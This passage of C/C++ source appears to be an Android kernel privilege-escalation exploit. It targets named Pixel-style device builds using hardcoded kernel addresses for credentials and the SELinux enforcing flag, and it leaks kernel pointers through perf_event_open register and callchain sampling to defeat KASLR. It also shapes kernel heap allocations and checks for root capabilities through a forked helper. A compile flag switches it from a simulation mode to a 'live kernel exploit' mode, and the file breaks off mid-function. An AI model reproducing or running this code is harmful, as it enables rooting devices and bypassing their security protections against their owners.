#define _CRT_SECURE_NO_WARNINGS
#include <stdint.h>
#include <stddef.h>
#include <stdbool.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <errno.h>
#include <ctype.h>
#include <stdarg.h>
#include <time.h>

#ifdef _WIN32

#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <process.h>
#ifndef MAP_FAILED
#define MAP_FAILED ((void*)-1)
#endif

typedef int64_t ssize_t;
typedef int pid_t;
typedef int id_t;
typedef unsigned int mode_t;
typedef int socklen_t;
typedef unsigned int useconds_t;
typedef int cpu_set_t;
#define CPU_ZERO(s)   (*(s) = 0)
#define CPU_SET(c, s) (*(s) |= (1 << (c)))
#define PR_SET_PDEATHSIG 1
#define SIGKILL       9
#define CLONE_NEWNS   0x00020000
#define MS_REMOUNT    32
#define AT_FDCWD      (-100)
#define SYS_gettid    186
#define SYS_openat    257
#define SYS_setns     308
#define O_RDONLY      0
#define O_WRONLY      1
#define O_RDWR        2
#define O_CREAT       0x40
#define O_TRUNC       0x200
#define O_APPEND      0x400
#define O_CLOEXEC     0x80000
#define F_OK          0
#define MAP_SHARED    1
#define MAP_ANONYMOUS 0x20
#define PROT_READ     1
#define PROT_WRITE    2
#define AF_UNIX       1
#define AF_INET       2
#define SOCK_STREAM   1
#define SOCK_DGRAM    2
#define SOCK_CLOEXEC  0x80000
#define AF_INET6      23
#define MSG_DONTWAIT  0x40
#define SOL_SOCKET    0xffff
#define SO_REUSEADDR  0x0004
#define SO_LINGER     0x0080
#define IPPROTO_IPV6  41
#define IPV6_V6ONLY   27
#define IPV6_ADDRFORM 1
#define INADDR_LOOPBACK 0x7f000001
#define P_PID         1
#define WEXITED       4
#define WNOHANG       1
#define WNOWAIT       0x01000000
#define AF_UNSPEC     0
#define SYS_getresuid 147
#define ENOSYS        40
struct sockaddr    { unsigned short sa_family; char sa_data[14]; };
struct sockaddr_in { unsigned short sin_family; uint16_t sin_port; struct { uint32_t s_addr; } sin_addr; char sin_zero[8]; };
struct sockaddr_in6 { unsigned short sin6_family; uint16_t sin6_port; uint32_t sin6_flowinfo; struct { uint8_t s6_addr[16]; } sin6_addr; uint32_t sin6_scope_id; };
struct sockaddr_un { unsigned short sun_family; char sun_path[108]; };
struct linger { int l_onoff; int l_linger; };
struct stat { unsigned short st_mode; unsigned int st_uid; unsigned int st_gid; };
typedef struct { int si_pid; unsigned int si_status; } siginfo_t;
static inline uint16_t htons(uint16_t v) { return (uint16_t)((v >> 8) | (v << 8)); }
static inline uint16_t ntohs(uint16_t v) { return htons(v); }
static inline uint32_t htonl(uint32_t v) { return (v >> 24) | ((v >> 8) & 0xff00) | ((v << 8) & 0xff0000) | (v << 24); }
static inline uint32_t ntohl(uint32_t v) { return htonl(v); }
static inline void usleep(unsigned long us) { Sleep((DWORD)((us + 999) / 1000)); }
static inline int pause(void) { Sleep(3600000); return -1; }
static inline int close(int fd) { (void)fd; return 0; }
static inline long syscall(long num, ...) { (void)num; errno = ENOSYS; return -1; }
static inline int ioctl(int fd, unsigned long req, ...) { (void)fd; (void)req; errno = ENOSYS; return -1; }
static inline void *mmap(void *addr, size_t len, int prot, int flags, int fd, long off) {
    (void)addr; (void)len; (void)prot; (void)flags; (void)fd; (void)off; errno = ENOSYS; return (void*)-1;
}
static inline int munmap(void *addr, size_t len) { (void)addr; (void)len; return 0; }
static inline int sched_setaffinity(int p, size_t sz, const cpu_set_t *m) { (void)p; (void)sz; (void)m; return 0; }
static inline int prctl(int o, ...) { (void)o; return 0; }
static inline int setenv(const char *n, const char *v, int ov) {
    (void)n; (void)v; (void)ov; return 0;
}
static inline int setns(int fd, int ns) { (void)fd; (void)ns; errno = ENOSYS; return -1; }
static inline int mount(const char *s, const char *t, const char *f, unsigned long fl, const void *d) {
    (void)s; (void)t; (void)f; (void)fl; (void)d; return 0;
}
static inline ssize_t getxattr(const char *p, const char *n, void *v, size_t s) { (void)p; (void)n; (void)v; (void)s; return -1; }
static inline int setxattr(const char *p, const char *n, const void *v, size_t s, int f) { (void)p; (void)n; (void)v; (void)s; (void)f; return -1; }
static inline int stat(const char *p, struct stat *st) { (void)p; if (st) memset(st, 0, sizeof(*st)); return -1; }
static inline int fchmod(int fd, mode_t m) { (void)fd; (void)m; return 0; }
static inline int fchown(int fd, unsigned int u, unsigned int g) { (void)fd; (void)u; (void)g; return 0; }
static inline int fsync(int fd) { (void)fd; return 0; }
static inline int chmod(const char *p, mode_t m) { (void)p; (void)m; return 0; }
static inline int dup2(int a, int b) { (void)a; (void)b; return b; }
static inline int pipe(int f[2]) { f[0] = -1; f[1] = -1; errno = ENOSYS; return -1; }
static inline int socketpair(int d, int t, int p, int sv[2]) { (void)d; (void)t; (void)p; if (sv) { sv[0] = -1; sv[1] = -1; } errno = ENOSYS; return -1; }
static inline int socket(int d, int t, int p) { (void)d; (void)t; (void)p; errno = ENOSYS; return -1; }
static inline int connect(int s, const struct sockaddr *a, socklen_t l) { (void)s; (void)a; (void)l; errno = ENOSYS; return -1; }
static inline int bind(int s, const struct sockaddr *a, socklen_t l) { (void)s; (void)a; (void)l; errno = ENOSYS; return -1; }
static inline int listen(int s, int b) { (void)s; (void)b; errno = ENOSYS; return -1; }
static inline int accept(int s, struct sockaddr *a, socklen_t *l) { (void)s; (void)a; (void)l; errno = ENOSYS; return -1; }
static inline int accept4(int s, struct sockaddr *a, socklen_t *l, int f) { (void)s; (void)a; (void)l; (void)f; errno = ENOSYS; return -1; }
static inline int getsockname(int s, struct sockaddr *a, socklen_t *l) { (void)s; (void)a; (void)l; errno = ENOSYS; return -1; }
static inline int setsockopt(int s, int l, int o, const void *v, socklen_t n) { (void)s; (void)l; (void)o; (void)v; (void)n; errno = ENOSYS; return -1; }
static inline ssize_t send(int s, const void *b, size_t n, int f) { (void)s; (void)b; (void)n; (void)f; errno = ENOSYS; return -1; }
static inline ssize_t recv(int s, void *b, size_t n, int f) { (void)s; (void)b; (void)n; (void)f; errno = ENOSYS; return -1; }
static inline int waitid(int t, int id, siginfo_t *i, int o) { (void)t; (void)id; (void)i; (void)o; errno = ENOSYS; return -1; }
static inline FILE *popen(const char *c, const char *m) { (void)c; (void)m; return nullptr; }
static inline int pclose(FILE *f) { (void)f; return 0; }
static inline pid_t fork(void) { errno = ENOSYS; return -1; }
static inline int execv(const char *p, char *const a[]) { (void)p; (void)a; errno = ENOSYS; return -1; }
static inline int access(const char *p, int m) { (void)p; (void)m; return -1; }
static inline int setuid(unsigned int u) { (void)u; return -1; }
static inline int getuid(void) { return 2000; }
static inline int geteuid(void) { return 2000; }
#else
#include <unistd.h>
#include <fcntl.h>
#include <sched.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <sys/socket.h>
#include <sys/un.h>
#include <sys/prctl.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/wait.h>
#include <signal.h>
#include <sys/uio.h>
#include <sys/mount.h>
#include <sys/xattr.h>
#include <sys/syscall.h>
#include <sys/utsname.h>
#include <sys/system_properties.h>
#include <linux/perf_event.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#endif

static constexpr long NR_close           = 57;
static constexpr long NR_setuid          = 146;
static constexpr long NR_getuid          = 174;
static constexpr long NR_geteuid         = 175;
static constexpr long NR_socket          = 198;
static constexpr long NR_perf_event_open = 241;

#ifdef _WIN32
static constexpr unsigned long PERF_EVENT_IOC_ENABLE   = 0x2400;
static constexpr unsigned long PERF_EVENT_IOC_DISABLE  = 0x2401;
static constexpr unsigned long PERF_EVENT_IOC_SET_FILTER = 0x40082406;
static constexpr unsigned long PERF_EVENT_IOC_ID       = 0x2407;
#endif
#ifndef FS_IOC_GETFLAGS
static constexpr unsigned long FS_IOC_GETFLAGS         = 0x80086601;
#endif
#ifndef FS_IOC_SETFLAGS
static constexpr unsigned long FS_IOC_SETFLAGS         = 0x40086602;
#endif
#ifndef FS_IMMUTABLE_FL
static constexpr uint32_t      FS_IMMUTABLE_FL         = 0x10;
#endif

static constexpr uint32_t HELPER_READY_MAGIC = 0x52445931;
static constexpr uint32_t HELPER_STATUS_MAGIC = 0x50474552;

struct TargetProfile {
    const char *name;
    const char *incremental;
    const char *device;
    uint64_t    cfi_jump_table;
    uint64_t    cred_return_site;
    uint64_t    selinux_enforcing;
    uint64_t    zero_marker;
    uint32_t   *oracle_sites;
    uint32_t    site_count;
};

#include "oracle_sites.inc"

static const TargetProfile kPantherProfile = {
    "panther", "4183210024500610", "panther",
    0xffffffc00943ffc0ULL, 0xffffffc00820b1d0ULL,
    0xffffffc00a9431d8ULL, 0xffffffc00a8ed000ULL,
    (uint32_t*)kPantherOracleSites, 202,
};
static const TargetProfile kEurekaProfile = {
    "eureka", "53145330037100520", "eureka",
    0xffffffc0094400c0ULL, 0xffffffc00820b370ULL,
    0xffffffc00a9531d8ULL, 0xffffffc00a8fd000ULL,
    (uint32_t*)kEurekaOracleSites, 153,
};

static const char *kCgroupPaths[18] = {
    "/sys/fs/cgroup/uid_0/cgroup.procs",
    "/sys/fs/cgroup/uid_1000/cgroup.procs",
    "/sys/fs/cgroup/uid_2000/cgroup.procs",
    "/sys/fs/cgroup/cgroup.procs",
    "/sys/fs/cgroup/system/cgroup.procs",
    "/sys/fs/cgroup/system.slice/cgroup.procs",
    "/dev/cpuset/uid_0/cgroup.procs",
    "/dev/cpuset/cgroup.procs",
    "/dev/cpuctl/uid_0/cgroup.procs",
    "/dev/cpuctl/cgroup.procs",
    "/dev/stune/uid_0/cgroup.procs",
    "/dev/stune/cgroup.procs",
    "/dev/blkio/uid_0/cgroup.procs",
    "/dev/blkio/cgroup.procs",
    "/acct/uid_0/cgroup.procs",
    "/acct/cgroup.procs",
    "/sys/fs/cgroup/memory/uid_0/cgroup.procs",
    "/sys/fs/cgroup/memory/cgroup.procs",
};

static const struct { const char *name; uint32_t cred_off; } kCapFields[5] = {
    {"CapInh", 0x28}, {"CapPrm", 0x30}, {"CapEff", 0x38},
    {"CapBnd", 0x40}, {"CapAmb", 0x48},
};
static constexpr uint64_t FULL_CAPS = 0x1FFFFFFFFFFULL;

static const TargetProfile *g_profile = nullptr;
static uint64_t  g_kernel_slide      = 0;
static uint8_t   g_slide_known       = 0;
static uint64_t  g_oracle_mask       = 0x1FFFFFFFFULL;
static int       g_tp_kmem_cache_alloc = 0;
static int       g_tp_kmalloc_8k     = 0;
static uint64_t  g_missed_block      = 0;

static int g_helper_pid    = -1;
static int g_helper_req_fd = -1;
static int g_helper_resp_fd= -1;

static int  g_carrier_fds[512][2];
static int  g_carrier_sends[512];
static int  g_capture_fds[256];
static uint64_t g_callchain_frames[512];
static uint32_t g_callchain_count;
static unsigned g_carrier_sends_total = 0;
static uint16_t g_vote_histogram[0x80000];

struct HelperStatus {
    uint32_t magic;
    int32_t  setuid0_rc;
    int32_t  setuid0_errno;
    uint32_t resuid[3];
    uint32_t self_proc_ok;
    uint32_t self_proc_uid;
    uint32_t self_enforce;
    uint32_t has_caps_report;
    uint64_t cap[5];
    uint64_t reg_cred;
    uint64_t own_slide;
};
static_assert(sizeof(HelperStatus) == 96, "helper status packet must be 96 bytes");

#ifndef OOT4_LIVE_KERNEL_EXPLOIT
static constexpr bool kSimulation = true;
#else
static constexpr bool kSimulation = false;
#endif

static void log_printf(const char *fmt, ...) {
    va_list ap; va_start(ap, fmt);
    vfprintf(stderr, fmt, ap);
    va_end(ap);
}

struct PerfSampleRec {
    uint64_t zero;
    uint64_t call_site;
    uint64_t ptr;
    uint64_t bytes_req;
    uint64_t bytes_alloc;
    uint32_t minus1;
    uint32_t pad;
};
static_assert(sizeof(PerfSampleRec) == 48, "48-byte perf sample record");

struct PerfRingState {
    uint8_t  *base = nullptr;
    size_t    len = 0;
    int       fd = -1;
};

static char *read_file_to_buf(const char *path, size_t *out_len, size_t cap) {
    if (out_len) *out_len = 0;
    if (cap == 0) return nullptr;
    FILE *fp = fopen(path, "rb");
    if (!fp) return nullptr;
    char *buf = (char*)malloc(cap + 1);
    if (!buf) { fclose(fp); return nullptr; }
    size_t n = fread(buf, 1, cap, fp);
    fclose(fp);
    buf[n] = '\0';
    if (out_len) *out_len = n;
    return buf;
}

static ssize_t sys_read(int fd, void *buf, size_t n);
static ssize_t sys_write(int fd, const void *buf, size_t n);

static bool write_all_retry_eintr(int fd, const void *buf, size_t len) {
    const uint8_t *p = (const uint8_t*)buf;
    while (len) {
        ssize_t n = (ssize_t)sys_write(fd, p, len);
        if (n < 0 && errno == EINTR) continue;
        if (n <= 0) return false;
        p += n; len -= (size_t)n;
    }
    return true;
}

static ssize_t sys_read(int fd, void *buf, size_t n) {
#ifdef _WIN32
    (void)fd; (void)buf; (void)n; errno = ENOSYS; return -1;
#else
    return read(fd, buf, n);
#endif
}
static ssize_t sys_write(int fd, const void *buf, size_t n) {
#ifdef _WIN32
    (void)fd; (void)buf; (void)n; errno = ENOSYS; return -1;
#else
    return write(fd, buf, n);
#endif
}

[[maybe_unused]] static void android_log_write(const char *msg) {
    if (!msg) return;
    fputs(msg, stderr);
#if defined(OOT4_LIVE_KERNEL_EXPLOIT) && !defined(_WIN32)
    int lfd = socket(AF_UNIX, SOCK_DGRAM | SOCK_CLOEXEC, 0);
    if (lfd >= 0) {
        struct sockaddr_un su = {}; su.sun_family = AF_UNIX;
        strcpy(su.sun_path, "/dev/socket/logdw");
        sendto(lfd, msg, strlen(msg), 0, (struct sockaddr*)&su, sizeof(su));
        close(lfd);
    }
#endif
}

static void property_get(const char *key, char *out) {
#ifndef _WIN32

    out[0] = '\0';
    if (__system_property_get(key, out) > 0) return;
#endif
    size_t n = 0;
    char *buf = read_file_to_buf("/system/build.prop", &n, 0x10000);
    if (buf) {
        size_t kl = strlen(key);
        char *cur = buf, *end = buf + n;
        while (cur < end) {
            char *nl = (char*)memchr(cur, '\n', (size_t)(end - cur));
            char *line_end = nl ? nl : end;
            *line_end = '\0';
            if (cur[0] != '#' && !strncmp(cur, key, kl) && cur[kl] == '=') {
                snprintf(out, 128, "%s", cur + kl + 1);
                size_t l = strlen(out);
                while (l && (out[l-1] == '\n' || out[l-1] == '\r')) out[--l] = 0;
            }
            cur = nl ? nl + 1 : end;
        }
        free(buf);
    }
}
static void read_build_prop(const char *key, char *out) { property_get(key, out); }
static void run_getprop(const char *key, char *out) {
    (void)key; out[0] = '\0';
}

static int g_sim_enforce = 1;
static int read_selinux_enforce() {
    if (kSimulation) return g_sim_enforce;
    char b[16] = {0}; size_t n = 0;
    char *s = read_file_to_buf("/sys/fs/selinux/enforce", &n, sizeof(b)-1);
    if (!s || !n) { free(s); return -1; }
    int v = atoi(s); free(s); return v;
}
static bool wait_for_selinux_enforce(int want, int polls, unsigned us) {
    for (int i = 0; i < polls; ++i) {
        if (read_selinux_enforce() == want) return true;
        if (us) usleep(us);
    }
    return read_selinux_enforce() == want;
}

static int write_cgroup_pid(const char *path, long tid) {
    char val[32]; snprintf(val, sizeof(val), "%ld", tid);
    int fd = (int)syscall(SYS_openat, AT_FDCWD, path, 524289 , 0);
    if (fd < 0) return -1;
    bool ok = write_all_retry_eintr(fd, val, strlen(val));
    close(fd); return ok ? 0 : -1;
}

static bool read_proc_uid_status(int pid, uint32_t *out_uid) {
    char path[96]; snprintf(path, sizeof(path), "/proc/%d/status", pid);
    size_t n = 0; char *buf = read_file_to_buf(path, &n, 0x4000);
    if (!buf) return false;
    bool ok = false;
    char *p = strstr(buf, "Uid:");
    if (p) {
        unsigned r = 0, e = 0, s = 0, f = 0;
        if (sscanf(p + 4, "%u %u %u %u", &r, &e, &s, &f) == 4) {
            *out_uid = e; ok = true;
        }
    }
    free(buf); return ok;
}

static bool read_proc_capabilities(const char *path, uint64_t cap[5]) {
    size_t n = 0; char *buf = read_file_to_buf(path, &n, 0x4000);
    if (!buf) return false;
    bool ok = true;
    for (unsigned i = 0; i < 5; ++i) {
        char key[32], *p; snprintf(key, sizeof(key), "%s:", kCapFields[i].name);
        p = strstr(buf, key);
        cap[i] = p ? (uint64_t)strtoull(p + strlen(key), nullptr, 16) : 0;
        if (!p) ok = false;
    }
    free(buf); return ok;
}

static int sub_223578(const char *name) {
    char path[256];
    size_t n = 0;
    snprintf(path, sizeof(path), "/sys/kernel/tracing/events/kmem/%s/id", name);
    char *s = read_file_to_buf(path, &n, 32);
    if (!s) {
        snprintf(path, sizeof(path), "/sys/kernel/debug/tracing/events/kmem/%s/id", name);
        s = read_file_to_buf(path, &n, 32);
        if (!s) return 0;
    }
    int id = 0;
    if (n >= 1 && s[0] >= '0' && s[0] <= '9') id = atoi(s);
    free(s);
    return id;
}

static int perf_open_tracepoint_raw(unsigned id, const char *filter) {
#ifdef OOT4_LIVE_KERNEL_EXPLOIT
#ifndef _WIN32
    struct perf_event_attr attr = {};
    attr.type = 2; attr.size = sizeof(attr); attr.config = id;
    attr.sample_period = 1; attr.sample_type = 0x400 ;
    attr.disabled = 1; attr.wakeup_events = 1;
    int fd = (int)syscall(NR_perf_event_open, &attr, 0, -1, -1, 0);
    if (fd < 0) return -1;
    if (filter && ioctl(fd, 0x40082406 , filter) != 0) { close(fd); return -1; }
    return fd;
#else
    (void)id; (void)filter; return -1;
#endif
#else
    (void)id; (void)filter; return -1;
#endif
}
static bool sub_223684(unsigned id, void *scratch) {
    (void)scratch;
#ifdef OOT4_LIVE_KERNEL_EXPLOIT
    int fd = perf_open_tracepoint_raw(id, "bytes_req == 2496");
    if (fd >= 0) { close(fd); return true; }
    return false;
#else
    log_printf("[trace] perf probe kmem_cache_alloc id=%u filter=\"bytes_req == 2496\"\n", id);
    return id != 0;
#endif
}
static bool sub_223908(unsigned id) {
#ifdef OOT4_LIVE_KERNEL_EXPLOIT
    int fd = perf_open_tracepoint_raw(id, "bytes_req == 8192");
    if (fd >= 0) { close(fd); return true; }
    return false;
#else
    log_printf("[trace] perf probe kmalloc id=%u filter=\"bytes_req == 8192\"\n", id);
    return id != 0;
#endif
}

static pid_t sub_22C954() {
#ifdef OOT4_LIVE_KERNEL_EXPLOIT
    return fork();
#else
    return -1;
#endif
}

static int wait_read_exact(int fd, void *buf, size_t len, int timeout_ms) {
    uint8_t *p = (uint8_t*)buf; size_t got = 0;
    (void)timeout_ms;
    while (got < len) {
        ssize_t n = sys_read(fd, p + got, len - got);
        if (n <= 0) {
            if (n < 0 && errno == EINTR) continue;
            return (int)got;
        }
        got += (size_t)n;
    }
    return (int)got;
}

static int perf_open_raw(unsigned tp_id, unsigned pid_or_cpu, const char *filter) {
#ifdef OOT4_LIVE_KERNEL_EXPLOIT
#ifndef _WIN32
    struct perf_event_attr attr = {};
    attr.type = 2; attr.size = 64; attr.config = tp_id;
    attr.sample_period = 1; attr.sample_type = 0x400;
    attr.disabled = 1; attr.wakeup_events = 1;
    int fd = (int)syscall(NR_perf_event_open, &attr, (int)pid_or_cpu, -1, -1, 0);
    if (fd < 0) return -1;
    if (filter && ioctl(fd, 0x40082406, filter) != 0) { close(fd); return -1; }
    return fd;
#else
    (void)tp_id; (void)filter; return -1;
#endif
#else
    log_printf("[trace] perf_event_open(type=TRACEPOINT=2, config=%u, pid=0, filter=\"%s\")\n",
               tp_id, filter ? filter : "");
    (void)tp_id; (void)filter; return -1;
#endif
}
static void *mmap_perf_ring(int pfd, size_t len) {
    if (pfd < 0) return nullptr;
    void *m = mmap(nullptr, len, PROT_READ | PROT_WRITE, MAP_SHARED, pfd, 0);
    return (m == MAP_FAILED) ? nullptr : m;
}

static int perf_read_samples(PerfRingState *rs, void *out, int max_records) {
    if (!rs || !rs->base || max_records <= 0) return 0;
    PerfSampleRec *dst = (PerfSampleRec*)out;
    const uint8_t *meta = rs->base;
    (void)meta;
#ifdef OOT4_LIVE_KERNEL_EXPLOIT
    uint64_t head = *(volatile uint64_t*)(meta + 1024);
    uint64_t tail = *(volatile uint64_t*)(meta + 1032);
    uint64_t data_off  = *(uint64_t*)(meta + 1040); if (!data_off) data_off = 4096;
    uint64_t data_size = *(uint64_t*)(meta + 1048); if (!data_size) data_size = rs->len - data_off;
#else
    uint64_t head = 0, tail = 0;
    uint64_t data_off = 4096, data_size = rs->len ? rs->len - 4096 : 262144;
#endif
    if (data_off >= rs->len) return 0;
    if (data_size == 0 || data_size + data_off > rs->len) data_size = rs->len - data_off;
    uint64_t mask = data_size - 1;
    const uint8_t *ring = rs->base + data_off;
    int n = 0;
    while (tail + 8 <= head && n < max_records) {
        uint64_t rpos = tail & mask;
        uint8_t hdr[8];
        for (int k = 0; k < 8; ++k) hdr[k] = ring[(rpos + k) & mask];
        uint32_t type = *(uint32_t*)hdr;
        uint16_t size = *(uint16_t*)(hdr + 6);
        if (size <= 7) break;
        if (type == 9 && size >= 12) {
            uint8_t rec12[12];
            for (int k = 0; k < 12; ++k) rec12[k] = ring[(rpos + k) & mask];
            uint32_t raw_size = *(uint32_t*)(rec12 + 8);
            if (raw_size <= 4096 && raw_size + 12 <= (uint32_t)size) {
                uint8_t payload[4096];
                for (uint32_t k = 0; k < raw_size; ++k)
                    payload[k] = ring[(rpos + 12 + k) & mask];
                if (raw_size >= 32) {

                    PerfSampleRec *r = &dst[n];
                    memset(r, 0, sizeof(*r));
                    r->call_site   = *(uint64_t*)(payload + 8);
                    r->ptr         = *(uint64_t*)(payload + 16);
                    r->bytes_req   = *(uint64_t*)(payload + 24);
                    r->bytes_alloc = *(uint64_t*)(payload + 32);
                    r->minus1      = 0xFFFFFFFFu;
                    ++n;
                }
            }
        }
        tail += size;
    }
#ifdef OOT4_LIVE_KERNEL_EXPLOIT
    *(volatile uint64_t*)(meta + 1032) = tail;
#endif
    return n;
}
static int perf_open_capture(PerfRingState *cap, int tp_id, long tid) {
    cap->base = nullptr; cap->len = 0; cap->fd = -1;
    int fd = perf_open_raw((unsigned)tp_id, (unsigned)tid, "bytes_req == 8192");
    if (fd < 0) return -1;
    void *m = mmap_perf_ring(fd, 266240);
    if (!m) { close(fd); return -1; }
    cap->base = (uint8_t*)m; cap->len = 266240; cap->fd = fd;
    return fd;
}
static void perf_event_disable(int fd) {
    if (fd >= 0) ioctl(fd, 0x2401 , 0);
}
static void perf_close_capture(PerfRingState *cap) {
    if (cap->base) { munmap(cap->base, cap->len); cap->base = nullptr; }
    if (cap->fd >= 0) { close(cap->fd); cap->fd = -1; }
    cap->len = 0;
}

#if defined(OOT4_LIVE_KERNEL_EXPLOIT) && !defined(_WIN32)

static uint32_t perf_callchain_ring_collect(void *ring_base, size_t ring_len) {
    uint8_t *meta = (uint8_t*)ring_base;
    uint64_t head = *(volatile uint64_t*)(meta + 1024);
    uint64_t tail = *(volatile uint64_t*)(meta + 1032);
    uint64_t data_off  = *(uint64_t*)(meta + 1040); if (!data_off) data_off = 4096;
    uint64_t data_size = *(uint64_t*)(meta + 1048); if (!data_size) data_size = ring_len - data_off;
    if (data_off >= ring_len) return 0;
    if (data_size == 0 || data_size + data_off > ring_len) data_size = ring_len - data_off;
    uint64_t mask = data_size - 1;
    uint8_t *ring = meta + data_off;
    uint32_t count = g_callchain_count;
    while (tail < head) {
        uint8_t hdr[8];
        for (int k = 0; k < 8; ++k) hdr[k] = ring[(tail + k) & mask];
        uint16_t size = *(uint16_t*)(hdr + 6);
        if (size < 8) break;
        uint32_t type = *(uint32_t*)hdr;
        if (type == 9 && (uint32_t)(size - 8) >= 0x10) {

            uint64_t nr = 0;
            for (int k = 0; k < 8; ++k) nr |= (uint64_t)ring[(tail + 16 + k) & mask] << (8 * k);
            uint64_t max_nr = (uint64_t)(size - 24) / 8;
            if (nr > max_nr) nr = max_nr;
            for (uint64_t i = 1; i < nr; ++i) {
                uint64_t off = 24 + 8 * i;
                uint64_t ip = 0;
                for (int k = 0; k < 8; ++k) ip |= (uint64_t)ring[(tail + off + k) & mask] << (8 * k);
                if (ip + 4096 >= 0xFFFF000000001000ULL && count <= 0x1FF) {
                    bool seen = false;
                    for (uint32_t j = 0; j < count; ++j) if (g_callchain_frames[j] == ip) { seen = true; break; }
                    if (!seen) { g_callchain_frames[count++] = ip; g_callchain_count = count; }
                }
            }
        }
        tail += size;
        *(volatile uint64_t*)(meta + 1032) = tail;
    }
    return count;
}

static int soft_perf_regs_leak(unsigned pid_unused, int mode,
                               uint64_t *out_pairs, uint32_t *out_count) {
    if (!out_count) return -1;
    *out_count = 0;
    struct perf_event_attr attr = {};
    attr.type = 0;
    attr.size = 112;
    attr.config = 0;
    attr.sample_period = 2000;
    attr.sample_type = 0x40001;
    attr.disabled = 1;
    attr.exclude_kernel = 1;
    attr.exclude_hv = 1;
    attr.wakeup_events = 1;
    attr.sample_regs_intr = 0x1FFFFFFFFULL;
    int pfd = (int)syscall(NR_perf_event_open, &attr, 0, -1, -1, 0);
    if (pfd < 0) {
        if (errno != EINVAL) { log_printf("[-] soft perf open: %s\n", strerror(errno)); return -1; }
        attr.sample_regs_intr = 0x3FFFFFFFULL;
        pfd = (int)syscall(NR_perf_event_open, &attr, 0, -1, -1, 0);
        if (pfd < 0) { log_printf("[-] soft perf open(2): %s\n", strerror(errno)); return -1; }
    }
    g_oracle_mask = attr.sample_regs_intr;
    void *ring = mmap_perf_ring(pfd, 266240);
    if (!ring) { log_printf("[-] soft perf mmap: %s\n", strerror(errno)); close(pfd); return -1; }
    ioctl(pfd, 0x2403 , 0);
    ioctl(pfd, PERF_EVENT_IOC_ENABLE, 0);

    for (int i = 0; i < 0x2000; ++i) {
        if (mode & 1) {
            syscall(NR_getuid);
        } else {
            char opt[248];
            socklen_t optlen = 248;
            getsockopt((int)pid_unused, 6 , 11 , opt, &optlen);
        }
    }
    ioctl(pfd, PERF_EVENT_IOC_DISABLE, 0);

    struct { uint64_t addr; uint32_t count; uint32_t pad; } found[512];
    uint32_t nfound = 0;
    uint8_t *meta = (uint8_t*)ring;
    uint64_t head = *(volatile uint64_t*)(meta + 1024);
    uint64_t tail = *(volatile uint64_t*)(meta + 1032);
    uint64_t data_off  = *(uint64_t*)(meta + 1040); if (!data_off) data_off = 4096;
    uint64_t data_size = *(uint64_t*)(meta + 1048); if (!data_size) data_size = 266240 - data_off;
    if (data_size == 0 || data_size + data_off > 266240) data_size = 266240 - data_off;
    uint64_t mask = data_size - 1;
    uint8_t *rbuf = meta + data_off;
    while (tail < head) {
        uint8_t hdr[8];
        for (int k = 0; k < 8; ++k) hdr[k] = rbuf[(tail + k) & mask];
        uint16_t size = *(uint16_t*)(hdr + 6);
        if (size < 8) break;
        uint32_t type = *(uint32_t*)hdr;
        if (type == 9 && size <= 0x200) {
            uint8_t rec[512];
            for (uint32_t k = 0; k < size; ++k) rec[k] = rbuf[(tail + k) & mask];
            uint64_t abi = *(uint64_t*)(rec + 16);
            if (abi == 2) {
                uint64_t pos = 24;
                for (int r = 0; r < 33; ++r) {
                    if (((g_oracle_mask >> r) & 1) == 0) continue;
                    if (pos + 8 > (uint64_t)size) break;
                    uint64_t val = *(uint64_t*)(rec + pos);
                    pos += 8;
                    if (val < 0xFFFFFF8000000000ULL) continue;
                    if (g_slide_known) {
                        uint64_t d = val - g_kernel_slide + 0x4008000000ULL;
                        if (d < 0x20000001ULL) continue;
                    }
                    bool hit = false;
                    for (uint32_t i = 0; i < nfound; ++i) {
                        if (found[i].addr == val) { found[i].count++; hit = true; break; }
                    }
                    if (!hit && nfound < 0x200) {
                        found[nfound].addr = val; found[nfound].count = 1; found[nfound].pad = 0;
                        ++nfound;
                    }
                }
            }
        }
        tail += size;
        *(volatile uint64_t*)(meta + 1032) = tail;
    }
    munmap(ring, 266240);
    close(pfd);
    if (nfound == 0) { log_printf("[-] soft perf: no kernel pointers (mode=%d head=%llu)\n", mode, (unsigned long long)head); return -1; }

    uint32_t outn = 0;
    bool used[512] = {};
    while (outn < 32) {
        int best = -1; uint32_t bestc = 0;
        for (uint32_t i = 0; i < nfound; ++i) {
            if (used[i]) continue;
            bool dup = false;
            for (uint32_t j = 0; j < outn; ++j) if (out_pairs[2*j] == found[i].addr) { dup = true; break; }
            if (dup) { used[i] = true; continue; }
            if (found[i].count > bestc) { bestc = found[i].count; best = (int)i; }
        }
        if (best < 0) break;
        used[best] = true;
        out_pairs[2*outn] = found[best].addr;
        out_pairs[2*outn + 1] = found[best].count;
        ++outn;
    }
    *out_count = outn;
    return 0;
}

static int sub_21F6CC_live(uint64_t *slide) {
    if (!slide) return -1;
    uint64_t base_pairs[64] = {}, new_pairs[64] = {};
    uint32_t nbase = 0, nnew = 0;
    if (soft_perf_regs_leak(0xFFFFFFFFu, 1, base_pairs, &nbase) != 0) return -1;
    syscall(NR_setuid, syscall(NR_getuid));
    if (soft_perf_regs_leak(0xFFFFFFFFu, 1, new_pairs, &nnew) != 0 || nnew == 0) return -1;
    for (uint32_t i = 0; i < nnew; ++i) {
        uint64_t v = new_pairs[2*i];
        if (v + 0x4000000000ULL < 0xFFFFFFC000000000ULL) continue;
        bool in_base = false;
        for (uint32_t j = 0; j < nbase; ++j) if (base_pairs[2*j] == v) { in_base = true; break; }
        if (!in_base) { *slide = v; return 0; }
    }
    return -1;
}
#else
static int soft_perf_regs_leak(unsigned, int, uint64_t *, uint32_t *out_count) {
    if (out_count) *out_count = 0;
    return -1;
}
#endif

static int sub_220664(const uint32_t *sites, uint32_t site_count,
                      uint64_t *slide_out, uint32_t *votes_out) {
    memset(g_vote_histogram, 0, sizeof(g_vote_histogram));
    if (!sites || !site_count || !slide_out) return 0;
    uint32_t frames = 0;
#if defined(OOT4_LIVE_KERNEL_EXPLOIT) && !defined(_WIN32)

    struct perf_event_attr attr = {};
    attr.type = 0; attr.size = 64; attr.config = 0;
    attr.sample_period = 1000; attr.sample_type = 0x21;
    attr.disabled = 1; attr.exclude_kernel = 1; attr.exclude_hv = 1;
    attr.wakeup_events = 1;
    int pfd = (int)syscall(NR_perf_event_open, &attr, 0, -1, -1, 0);
